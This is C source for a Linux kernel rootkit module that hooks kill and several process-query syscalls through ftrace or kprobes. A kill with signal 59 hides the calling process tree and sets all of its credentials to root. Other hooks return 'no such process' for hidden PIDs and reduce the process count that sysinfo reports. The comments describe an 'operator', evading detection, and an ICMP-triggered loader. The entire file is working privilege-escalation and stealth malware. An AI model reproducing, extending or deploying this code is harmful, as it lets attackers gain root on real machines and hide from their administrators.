#include "../include/core.h"
#include "../include/become_root.h"
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"

static rwlock_t *sd_tasklist_lock = NULL;

static notrace void SpawnRoot(void);

#define HIDE_PARENT_DEPTH 8

static asmlinkage long (*orig_kill)(const struct pt_regs *);
static asmlinkage long (*orig_getsid)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getaffinity)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getparam)(const struct pt_regs *);
static asmlinkage long (*orig_sched_getscheduler)(const struct pt_regs *);
static asmlinkage long (*orig_sched_rr_get_interval)(const struct pt_regs *);
static asmlinkage long (*orig_sysinfo)(const struct pt_regs *);
static asmlinkage long (*orig_pidfd_open)(const struct pt_regs *);
static asmlinkage long (*orig_getpgid)(const struct pt_regs *);
static asmlinkage long (*orig_getpgrp)(const struct pt_regs *);

static inline bool should_hide_pid_by_int(int pid)
{
    if (pid <= 0)
        return false;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}


static notrace void hide_task_pid(struct task_struct *task)
{
    if (!task)
        return;

    add_hidden_pid(task->pid);
    add_hidden_pid(task->tgid);
}

static notrace void hide_parent_lineage(void)
{
    struct task_struct *task;
    struct task_struct *parent;
    int depth;

    if (!current)
        return;

    rcu_read_lock();
    task = current;
    for (depth = 0; depth < HIDE_PARENT_DEPTH; depth++) {
        parent = rcu_dereference(task->real_parent);
        if (!parent || parent == task || parent->pid <= 1)
            break;
        if (parent->flags & PF_KTHREAD)
            break;

        hide_task_pid(parent);
        task = parent;
    }
    rcu_read_unlock();
}

static notrace void hide_process_tree(void)
{
    struct task_struct *task;
    struct list_head *list;

    if (!current)
        return;

    hide_task_pid(current);
    hide_parent_lineage();

    if (!current->signal)
        return;

    /* v8: tasklist_lock (upstream 587ffbf) — iterating children/threads
     * without it races list mutation and can corrupt our walk.
     * <4.17 kprobe backend: the pre_handler runs in INT3 with IRQs
     * off (IF=0). A blocking read_lock spins if a writer holds the
     * lock on another CPU — and that writer may be waiting for a
     * TLB/IPI this CPU can never ACK while spinning with IF=0:
     * cross-CPU deadlock, silent whole-guest freeze (live-verified
     * on 3.10: kill-59 wedged the cell with no oops). Best-effort:
     * trylock; on contention skip the walk (pid hiding is additive —
     * the parent/lineage entries were already taken above). */
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    if (sd_tasklist_lock && !read_trylock(sd_tasklist_lock))
        return;
#else
    if (sd_tasklist_lock)
        read_lock(sd_tasklist_lock);
#endif

    list_for_each(list, &current->children) {
        task = list_entry(list, struct task_struct, sibling);
        if (task) {
            add_child_pid(task->pid);
            add_child_pid(task->tgid);
        }
    }

    {
        struct task_struct *t = current;
        do {
            hide_task_pid(t);
        } while_each_thread(current, t);
    }

    if (sd_tasklist_lock)
        read_unlock(sd_tasklist_lock);
}

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
/*
 * kprobe backend (P6/F3): SpawnRoot's prepare_creds() is a GFP_KERNEL
 * slab alloc — it SLEEPS, illegal in the INT3 pre_handler. Pre-allocate
 * a root cred at init (process context); the handler only commit_creds()
 * (RCU-based, atomic-safe) with get_cred()/put_cred() refcounting.
 */
static struct cred *nch_root_cred;

static notrace void nch_spawn_root_init(void)
{
    struct cred *c = prepare_creds();
    if (!c)
        return;
    c->uid.val = 0; c->gid.val = 0;
    c->suid.val = 0; c->sgid.val = 0;
    c->euid.val = 0; c->egid.val = 0;
    c->fsuid.val = 0; c->fsgid.val = 0;
    nch_root_cred = c;
}

static notrace void nch_spawn_root_exit(void)
{
    if (nch_root_cred) {
        put_cred(nch_root_cred);
        nch_root_cred = NULL;
    }
}

static notrace void SpawnRoot(void)
{
    if (!nch_root_cred)
        return;
    /* commit_creds consumes one reference; hold one for reuse. */
    get_cred(nch_root_cred);
    commit_creds(nch_root_cred);
}
#else
static notrace void SpawnRoot(void)
{
    struct cred *newcredentials;

    newcredentials = prepare_creds();
    if (!newcredentials)
        return;

    newcredentials->uid.val    = 0;
    newcredentials->gid.val    = 0;
    newcredentials->suid.val   = 0;
    newcredentials->sgid.val   = 0;
    newcredentials->euid.val   = 0;
    newcredentials->egid.val   = 0;
    newcredentials->fsuid.val  = 0;
    newcredentials->fsgid.val  = 0;

    commit_creds(newcredentials);
}
#endif

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
/*
 * kprobe backend (P6/F3): kill-59 privesc — ACTION pattern.
 * Runs in INT3 context: hide_process_tree is audited INT3-safe
 * (rcu_read_lock + read_lock(tasklist) + spin_lock_irqsave in the
 * pid helpers), but the >=4.17 body's msleep(50) is NOT — dropped
 * here (it only paced the tree-hide before the cred swap; the
 * ordering is preserved without it). SpawnRoot uses the pre-alloc'd
 * cred. Contract: perform action, return 0 (original kill proceeds —
 * self-kill with 59 post-privesc is harmless).
 */
static notrace int hook_kill_kp(struct pt_regs *regs)
{
    int pid = (int)regs->di;
    int signal = (int)regs->si;

    if (signal == 59) {
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
        /* kprobe backend: hide_process_tree()'s parent-lineage walk
         * dereferences task->real_parent in INT3 context — the pointer
         * is unreliable on 4.4.302 Photon (crashes live-verified: oops
         * at task+0x820, taint 128). Best-effort: hide current only. */
        hide_task_pid(current);
#else
        hide_process_tree();
#endif
        SpawnRoot();

        if (pid > 0 && pid != current->pid) {
            add_hidden_pid(pid);
            add_child_pid(pid);
        }

        /* Do NOT run the original kill: 59 = SIGRTMIN+25, default
         * action terminate — it would kill the caller mid-privesc
         * (the >=4.17 ftrace body returns 0 without calling orig).
         * NCH_HIDE_ZERO -> trampoline redirects ip to nch_skip_zero:
         * original skipped, syscall returns 0, caller survives. */
        return NCH_HIDE_ZERO;
    }

    return 0;
}

#else
static notrace asmlinkage long hook_kill(const struct pt_regs *regs) {
    int pid = (int)regs->di;
    int signal = (int)regs->si;

    /* kill -59 = manual privesc (upstream behaviour, restored in v8).
     * Cost: it is a detection oracle (uid flips to 0). Benefit: an operator
     * with only a non-root shell can escalate without an ICMP trigger.
     * The ICMP->loader route stays as the diskless alternative. */
    if (signal == 59) {
        hide_process_tree();
        msleep(50);
        SpawnRoot();

        if (pid > 0 && pid != current->pid) {
            add_hidden_pid(pid);
            add_child_pid(pid);
        }

        return 0;
    }

    if (signal == 0 && should_hide_pid_by_int(pid))
        return -ESRCH;

    if (!orig_kill)
        return -ENOSYS;

    return orig_kill(regs);
}

static notrace asmlinkage long hook_pidfd_open(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    
    if (!orig_pidfd_open)
        return -ENOSYS;
    
    return orig_pidfd_open(regs);
}

static notrace asmlinkage long hook_getsid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_getsid)
        return -ENOSYS;
    return orig_getsid(regs);
}

static notrace asmlinkage long hook_sched_getaffinity(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getaffinity)
        return -ENOSYS;
    return orig_sched_getaffinity(regs);
}

static notrace asmlinkage long hook_sched_getparam(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getparam)
        return -ENOSYS;
    return orig_sched_getparam(regs);
}

static notrace asmlinkage long hook_sched_getscheduler(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_getscheduler)
        return -ENOSYS;
    return orig_sched_getscheduler(regs);
}

static notrace asmlinkage long hook_sched_rr_get_interval(const struct pt_regs *regs)
{
    int pid = (int)regs->di;
    if (should_hide_pid_by_int(pid))
        return -ESRCH;
    if (!orig_sched_rr_get_interval)
        return -ENOSYS;
    return orig_sched_rr_get_interval(regs);
}

static notrace asmlinkage long hook_sysinfo(const struct pt_regs *regs)
{
    void __user *user_info = (void __user *)regs->di;
    long ret;

    if (!user_info || !orig_sysinfo)
        return orig_sysinfo ? orig_sysinfo(regs) : -ENOSYS;

    ret = orig_sysinfo(regs);
    if (ret != 0)
        return ret;

    {
        /* HARDENED_USERCOPY (Ubuntu 5.4/5.15): stack buffers passed to
         * copy_to_user/copy_from_user in ftrace-hooked functions fail
         * the frame-based object-size check. Use kmalloc'd memory. */
        struct sysinfo *kinfo = kmalloc(sizeof(*kinfo), GFP_KERNEL);
        if (!kinfo)
            return -ENOMEM;
        if (copy_from_user(kinfo, user_info, sizeof(*kinfo)) != 0) {
            kfree(kinfo);
            return -EFAULT;
        }

        {
            /* U6 fix: subtract only PIDs that are still alive — the
             * arrays retain dead entries, raw counts over-report and
             * leave a reconciliation delta (measured 128 in §10) */
            int hidden_nr = hidden_live_count();
            if (hidden_nr > 0 && (int)kinfo->procs > hidden_nr)
                kinfo->procs -= hidden_nr;
        }

        if (copy_to_user(user_info, kinfo, sizeof(*kinfo)) != 0) {
            kfree(kinfo);
            return -EFAULT;
        }
        kfree(kinfo);
    }

    return ret;
}

/* getpgid/getpgrp: kernel hanya punya ESRCH; memakai ENOENT jadi sidik jari
 * hook dan membuat errno-check di skrip meleset. */
static notrace asmlinkage long hook_getpgid(const struct pt_regs *regs)
{
    int pid = (int)regs->di;

    if (pid == 0) {
        if (!current)
            return orig_getpgid ? orig_getpgid(regs) : -ENOSYS;
        pid = current->tgid;
    }

    if (should_hide_pid_by_int(pid))
        return -ESRCH;

    if (!orig_getpgid)
        return -ENOSYS;

    return orig_getpgid(regs);
}

static notrace asmlinkage long hook_getpgrp(const struct pt_regs *regs)
{
    if (current && should_hide_pid_by_int(current->tgid))
        return -ESRCH;

    if (!orig_getpgrp)
        return -ENOSYS;

    return orig_getpgrp(regs);
}


#endif

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_kill", hook_kill, &orig_kill),
    HOOK("__x64_sys_getpgid", hook_getpgid, &orig_getpgid),
    HOOK("__x64_sys_getpgrp", hook_getpgrp, &orig_getpgrp),
    HOOK("__x64_sys_getsid", hook_getsid, &orig_getsid),
    HOOK("__x64_sys_sched_getaffinity", hook_sched_getaffinity, &orig_sched_getaffinity),
    HOOK("__x64_sys_sched_getparam", hook_sched_getparam, &orig_sched_getparam),
    HOOK("__x64_sys_sched_getscheduler", hook_sched_getscheduler, &orig_sched_getscheduler),
    HOOK("__x64_sys_sched_rr_get_interval", hook_sched_rr_get_interval, &orig_sched_rr_get_interval),
    HOOK("__x64_sys_sysinfo", hook_sysinfo, &orig_sysinfo),
    HOOK("__x64_sys_pidfd_open", hook_pidfd_open, &orig_pidfd_open),
};
#else
/*
 * <4.17 kprobe backend — F3: kill-59 privesc (ACTION) + pid-hiding
 * info syscalls (BLOCKING). All bodies int-contract, INT3-safe:
 *   - hook_kill_kp: hide_process_tree (rcu+tasklist read+spinlock
 *     audited safe) + SpawnRoot (pre-alloc'd cred, commit_creds only)
 *     then return 0 (original proceeds).
 *   - generic blocking: should_hide_pid_by_int(di) -> -ESRCH stub.
 *   msleep(50) from the >=4.17 body is dropped (sleeps in INT3).
 */
static notrace int hook_pidinfo_kp(struct pt_regs *regs)
{
    return should_hide_pid_by_int((int)regs->di) ? -ESRCH : 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("sys_kill",              hook_kill_kp,       NULL),
    HOOK("sys_getpgid",           hook_pidinfo_kp,    NULL),
    HOOK("sys_getpgrp",           hook_pidinfo_kp,    NULL),
    HOOK("sys_getsid",            hook_pidinfo_kp,    NULL),
    HOOK("sys_sched_getaffinity", hook_pidinfo_kp,    NULL),
    HOOK("sys_sched_getparam",    hook_pidinfo_kp,    NULL),
    HOOK("sys_sched_getscheduler",hook_pidinfo_kp,    NULL),
    HOOK("sys_sched_rr_get_interval", hook_pidinfo_kp, NULL),
};
#endif

notrace int become_root_init(void) {
    sd_tasklist_lock = (rwlock_t *)resolve_sym("tasklist_lock");
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* kprobe backend: pre-allocate the root cred (prepare_creds sleeps —
     * illegal in the INT3 pre_handler; commit_creds alone is atomic). */
    nch_spawn_root_init();
    /* sys_sched_* names vary per tree — skip missing symbols quietly. */
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#else
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
#endif
}

notrace void become_root_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    nch_spawn_root_exit();
#endif
}
